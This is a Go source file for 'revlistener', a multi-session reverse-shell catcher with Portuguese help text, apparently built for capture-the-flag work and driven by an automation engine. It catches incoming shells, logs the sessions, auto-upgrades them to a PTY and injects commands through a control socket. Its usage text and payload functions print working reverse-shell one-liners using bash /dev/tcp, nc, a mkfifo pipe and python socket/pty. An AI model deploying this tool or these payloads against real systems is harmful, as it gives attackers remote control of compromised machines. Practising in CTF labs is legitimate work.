package main

import (
	"bufio"
	"context"
	"fmt"
	"net"
	"os"
	"os/signal"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"time"
)

const version = "1.0"

const detachKey = 0x1d

type session struct {
	id       int
	conn     net.Conn
	remote   string
	started  time.Time
	logFile  *os.File
	mu       sync.Mutex
	closed   bool
	attached bool
}

type listener struct {
	mu       sync.Mutex
	sessions map[int]*session
	next     int
	attached *session
	logDir   string
	quiet    bool
}

type options struct {
	bind      string
	port      int
	logDir    string
	upgrade   bool
	quiet     bool
	oneShot   bool
	jsonOut   bool
	onConnect string
	ctl       string
}

func usage() {
	fmt.Fprintf(os.Stderr, `revlistener %s — catcher de reverse shell multi-sessão (substituto de nc -lvnp)

USO
  revlistener -p <porta> [opções]

OPÇÕES
  -p, -port <n>    porta de escuta (obrigatória)
  -b, -bind <ip>   endereço de bind                              (padrão: 0.0.0.0)
  -l, -logdir <d>  diretório de log das sessões                  (padrão: ./rev-logs)
  -u, -upgrade     ao pegar a shell, tenta promover a PTY automaticamente
  -1, -oneshot     encerra após a primeira sessão fechar (comportamento do nc)
  -on-connect <c>  comando enviado a CADA sessão nova assim que conecta
                   (o ctfmotor usa para sondar a shell assim que ela chega)
  -ctl <socket>    abre um socket unix de controle, para mandar comando a uma
                   sessão JÁ aberta: send <id> <base64> | sessoes | upgrade <id>
                   | kill <id>. É por ele que o ctfmotor dirige a escalada.
  -q               menos ruído
  -json            emite NDJSON em stdout (eventos begin/session/end, EVENTOS.md);
                   a saída da shell remota vai só para o log da sessão
  -h, --help       esta ajuda

CONTROLE (quando anexado a uma sessão)
  Ctrl-]           volta ao MENU sem matar a sessão
No MENU:
  list             lista as sessões vivas
  attach <id>      anexa a uma sessão (alias: a <id>)
  kill <id>        encerra uma sessão
  upgrade          promove a sessão anexada a PTY (envia o one-liner de pty.spawn)
  quit             sai (mata todas as sessões)

PAYLOADS DE REVERSE SHELL (aponte para o IP da tun0)
  bash   bash -i >& /dev/tcp/<TUN0>/<porta> 0>&1
  sh     sh -i 2>&1 | nc <TUN0> <porta>
  py     python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("<TUN0>",<porta>));[os.dup2(s.fileno(),f) for f in(0,1,2)];pty.spawn("/bin/bash")'

EXEMPLOS
  # como "nc -lvnp 4444", mas multi-sessão e com log
  revlistener -p 4444

  # promove a PTY sozinho e loga em ctf-<N>/logs/
  revlistener -p 443 -u -l ctf-08/logs

  # imprime os one-liners prontos para o IP da tun0
  revlistener -p 4444 -payloads

  # modo motor: stdout carrega só NDJSON (a shell fica no log da sessão)
  revlistener -p 4444 -json | jq -c .
`, version)
}

func die(format string, a ...any) {
	fmt.Fprintf(os.Stderr, "revlistener: "+format+"\n", a...)
	fmt.Fprintln(os.Stderr, `tente "revlistener -h"`)
	jsonEnd(false, fmt.Sprintf(format, a...))
	os.Exit(2)
}

func parseArgs(argv []string) *options {
	o := &options{bind: "0.0.0.0", logDir: "rev-logs"}
	for i := 0; i < len(argv); i++ {
		a := argv[i]
		next := func() string {
			if i+1 >= len(argv) {
				die("a opção %s exige um valor", a)
			}
			i++
			return argv[i]
		}
		switch a {
		case "-h", "--help":
			usage()
			os.Exit(0)
		case "-p", "-port":
			o.port, _ = strconv.Atoi(next())
		case "-b", "-bind":
			o.bind = next()
		case "-l", "-logdir":
			o.logDir = next()
		case "-u", "-upgrade":
			o.upgrade = true
		case "-1", "-oneshot":
			o.oneShot = true
		case "-q":
			o.quiet = true
		case "-json", "--json":
			o.jsonOut = true
		case "-on-connect", "-onconnect":
			o.onConnect = next()
		case "-ctl":
			o.ctl = next()
		case "-payloads":
			printPayloads(o.port)
			os.Exit(0)
		default:
			die("opção desconhecida: %s", a)
		}
	}
	if o.port < 1 || o.port > 65535 {
		usage()
		fmt.Fprintln(os.Stderr, "\nrevlistener: informe -p <porta>")
		os.Exit(2)
	}
	return o
}

func main() {
	o := parseArgs(os.Args[1:])
	jsonOut = o.jsonOut
	jsonBegin(os.Args[1:])
	defer jsonEnd(true, "")
	if err := os.MkdirAll(o.logDir, 0o755); err != nil {
		die("logdir: %v", err)
	}
	ln, err := net.Listen("tcp", net.JoinHostPort(o.bind, strconv.Itoa(o.port)))
	if err != nil {
		die("bind %s:%d: %v", o.bind, o.port, err)
	}
	defer ln.Close()

	l := &listener{sessions: map[int]*session{}, next: 1, logDir: o.logDir, quiet: o.quiet}
	ctx, cancel := signal.NotifyContext(context.Background(), syscall.SIGTERM)
	defer cancel()

	if o.ctl != "" {
		if err := l.servirControle(o.ctl); err != nil {
			die("socket de controle %s: %v", o.ctl, err)
		}
		fmt.Fprintf(os.Stderr, "[*] controle em %s (%s)\n", o.ctl, ajudaControle)
	}

	fmt.Fprintf(os.Stderr, "revlistener %s :: escutando em %s:%d\n", version, o.bind, o.port)
	printLocalIPs(o.port)
	fmt.Fprintln(os.Stderr, "[*] Ctrl-] volta ao menu; no menu digite 'help'.")

	go func() {
		for {
			conn, err := ln.Accept()
			if err != nil {
				return
			}
			l.onAccept(conn, o)
		}
	}()

	l.controlLoop(ctx, o)
}

func (l *listener) onAccept(conn net.Conn, o *options) {
	l.mu.Lock()
	id := l.next
	l.next++
	logPath := filepath.Join(o.logDir, fmt.Sprintf("session-%d-%s.log", id, sanitize(conn.RemoteAddr().String())))
	lf, _ := os.Create(logPath)
	s := &session{id: id, conn: conn, remote: conn.RemoteAddr().String(), started: time.Now(), logFile: lf}
	l.sessions[id] = s
	first := len(l.sessions) == 1 && l.attached == nil
	l.mu.Unlock()

	emit("session", ev{"id": id, "remote": s.remote, "local": conn.LocalAddr().String(), "log": logPath})

	fmt.Fprintf(os.Stderr, "\n[+] sessão %d de %s (log: %s)\n", id, s.remote, logPath)

	go l.pump(s, o)

	if o.upgrade {
		time.Sleep(300 * time.Millisecond)
		s.write([]byte(ptyUpgradeCmd()))
	}
	if o.onConnect != "" {
		time.Sleep(600 * time.Millisecond)
		cmd := strings.TrimRight(o.onConnect, "\n") + "\n"
		s.write([]byte(cmd))
		emit("log", ev{"msg": "on-connect enviado à sessão " + strconv.Itoa(id), "lvl": "info"})
	}
	if first {
		l.attach(s)
	} else {
		fmt.Fprintf(os.Stderr, "[*] use 'attach %d' para entrar nela.\n", id)
	}
}

func (l *listener) pump(s *session, o *options) {
	buf := make([]byte, 4096)
	for {
		n, err := s.conn.Read(buf)
		if n > 0 {
			data := buf[:n]
			if s.logFile != nil {
				s.logFile.Write(data)
			}
			s.mu.Lock()
			att := s.attached
			s.mu.Unlock()
			if att && !jsonOut {
				os.Stdout.Write(data)
			}
		}
		if err != nil {
			break
		}
	}
	l.mu.Lock()
	delete(l.sessions, s.id)
	wasAttached := l.attached == s
	if wasAttached {
		l.attached = nil
	}
	l.mu.Unlock()
	s.close()
	fmt.Fprintf(os.Stderr, "\n[-] sessão %d encerrada.\n", s.id)
	if o.oneShot {
		fmt.Fprintln(os.Stderr, "[*] -oneshot: saindo.")
		jsonEnd(true, "")
		os.Exit(0)
	}
	if wasAttached {
		fmt.Fprint(os.Stderr, menuPrompt())
	}
}

func (s *session) write(b []byte) {
	s.mu.Lock()
	defer s.mu.Unlock()
	if !s.closed {
		s.conn.Write(b)
	}
}

func (s *session) close() {
	s.mu.Lock()
	defer s.mu.Unlock()
	if s.closed {
		return
	}
	s.closed = true
	s.conn.Close()
	if s.logFile != nil {
		s.logFile.Close()
	}
}

func (l *listener) attach(s *session) {
	l.mu.Lock()
	if l.attached != nil {
		l.attached.mu.Lock()
		l.attached.attached = false
		l.attached.mu.Unlock()
	}
	l.attached = s
	l.mu.Unlock()
	s.mu.Lock()
	s.attached = true
	s.mu.Unlock()
	fmt.Fprintf(os.Stderr, "\n[*] anexado à sessão %d (%s). Ctrl-] para voltar ao menu.\n", s.id, s.remote)
}

func (l *listener) controlLoop(ctx context.Context, o *options) {
	if !isTerminal(os.Stdin.Fd()) {
		l.daemonLoop(ctx)
		return
	}
	tty := true
	defer setRaw(false)
	reader := bufio.NewReader(os.Stdin)

	l.mu.Lock()
	menuNow := l.attached == nil
	l.mu.Unlock()
	if menuNow {
		fmt.Fprint(os.Stderr, menuPrompt())
	}

	one := make([]byte, 1)
	rawOn := false
	for {
		if ctx.Err() != nil {
			return
		}
		l.mu.Lock()
		att := l.attached
		l.mu.Unlock()

		if att != nil {
			if tty && !rawOn {
				setRaw(true)
				rawOn = true
			}
			n, err := reader.Read(one)
			if err != nil {
				return
			}
			if n == 1 && one[0] == detachKey {
				l.detach()
				setRaw(false)
				rawOn = false
				continue
			}
			att.write(one[:n])
			continue
		}

		if rawOn {
			setRaw(false)
			rawOn = false
		}
		line, err := reader.ReadString('\n')
		if err != nil {
			return
		}
		l.handleMenu(strings.TrimSpace(line), o)
		if l.attached == nil {
			fmt.Fprint(os.Stderr, menuPrompt())
		}
	}
}

func (l *listener) daemonLoop(ctx context.Context) {
	go func() {
		reader := bufio.NewReader(os.Stdin)
		for {
			line, err := reader.ReadBytes('\n')
			if len(line) > 0 {
				l.mu.Lock()
				att := l.attached
				l.mu.Unlock()
				if att != nil {
					att.write(line)
				}
			}
			if err != nil {
				return
			}
		}
	}()
	<-ctx.Done()
}

func (l *listener) detach() {
	l.mu.Lock()
	if l.attached != nil {
		l.attached.mu.Lock()
		l.attached.attached = false
		l.attached.mu.Unlock()
		l.attached = nil
	}
	l.mu.Unlock()
	fmt.Fprint(os.Stderr, "\n"+menuPrompt())
}

func (l *listener) handleMenu(cmd string, o *options) {
	fields := strings.Fields(cmd)
	if len(fields) == 0 {
		return
	}
	switch fields[0] {
	case "help", "?":
		fmt.Fprintln(os.Stderr, "  list | attach <id> | kill <id> | upgrade | quit")
	case "list", "ls", "sessions":
		l.listSessions()
	case "attach", "a":
		if len(fields) < 2 {
			fmt.Fprintln(os.Stderr, "uso: attach <id>")
			return
		}
		id, _ := strconv.Atoi(fields[1])
		l.mu.Lock()
		s := l.sessions[id]
		l.mu.Unlock()
		if s == nil {
			fmt.Fprintf(os.Stderr, "sessão %d não existe\n", id)
			return
		}
		l.attach(s)
	case "kill", "k":
		if len(fields) < 2 {
			fmt.Fprintln(os.Stderr, "uso: kill <id>")
			return
		}
		id, _ := strconv.Atoi(fields[1])
		l.mu.Lock()
		s := l.sessions[id]
		l.mu.Unlock()
		if s != nil {
			s.close()
			fmt.Fprintf(os.Stderr, "sessão %d encerrada\n", id)
		}
	case "upgrade":
		l.mu.Lock()
		s := l.attached
		l.mu.Unlock()
		if s == nil {
			fmt.Fprintln(os.Stderr, "anexe a uma sessão antes (attach <id>)")
			return
		}
		s.write([]byte(ptyUpgradeCmd()))
		fmt.Fprintln(os.Stderr, "[*] one-liner de PTY enviado")
	case "quit", "exit", "q":
		l.mu.Lock()
		for _, s := range l.sessions {
			s.close()
		}
		l.mu.Unlock()
		setRaw(false)
		jsonEnd(true, "")
		os.Exit(0)
	default:
		fmt.Fprintf(os.Stderr, "comando desconhecido: %s (help)\n", fields[0])
	}
}

func (l *listener) listSessions() {
	l.mu.Lock()
	defer l.mu.Unlock()
	if len(l.sessions) == 0 {
		fmt.Fprintln(os.Stderr, "  (nenhuma sessão)")
		return
	}
	for id, s := range l.sessions {
		mark := " "
		if l.attached == s {
			mark = "*"
		}
		fmt.Fprintf(os.Stderr, " %s %d  %s  há %s\n", mark, id, s.remote,
			time.Since(s.started).Truncate(time.Second))
	}
}

func menuPrompt() string { return "revlistener> " }

func ptyUpgradeCmd() string {
	return "python3 -c 'import pty;pty.spawn(\"/bin/bash\")' 2>/dev/null || " +
		"python -c 'import pty;pty.spawn(\"/bin/bash\")' 2>/dev/null || script -qc /bin/bash /dev/null\n"
}

func printPayloads(port int) {
	ips := localIPs()
	ip := "<TUN0>"
	for _, c := range ips {
		if strings.HasPrefix(c, "10.") {
			ip = c
			break
		}
	}
	printPayloadsFor(ip, port)
}

func printPayloadsFor(ip string, port int) {
	fmt.Printf("# reverse shells para %s:%d\n", ip, port)
	fmt.Printf("bash -i >& /dev/tcp/%s/%d 0>&1\n", ip, port)
	fmt.Printf("sh -i 2>&1 | nc %s %d\n", ip, port)
	fmt.Printf("python3 -c 'import os,pty,socket;s=socket.socket();s.connect((\"%s\",%d));[os.dup2(s.fileno(),f) for f in(0,1,2)];pty.spawn(\"/bin/bash\")'\n", ip, port)
	fmt.Printf("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc %s %d >/tmp/f\n", ip, port)
}

func printLocalIPs(port int) {
	for _, ip := range localIPs() {
		if strings.HasPrefix(ip, "10.") || strings.HasPrefix(ip, "172.") {
			fmt.Fprintf(os.Stderr, "[*] payload sugerido: bash -i >& /dev/tcp/%s/%d 0>&1\n", ip, port)
		}
	}
}

func localIPs() []string {
	var out []string
	addrs, err := net.InterfaceAddrs()
	if err != nil {
		return out
	}
	for _, a := range addrs {
		if ipn, ok := a.(*net.IPNet); ok && ipn.IP.To4() != nil && !ipn.IP.IsLoopback() {
			out = append(out, ipn.IP.String())
		}
	}
	return out
}

func sanitize(s string) string {
	return strings.NewReplacer(":", "_", "/", "_", " ", "_").Replace(s)
}
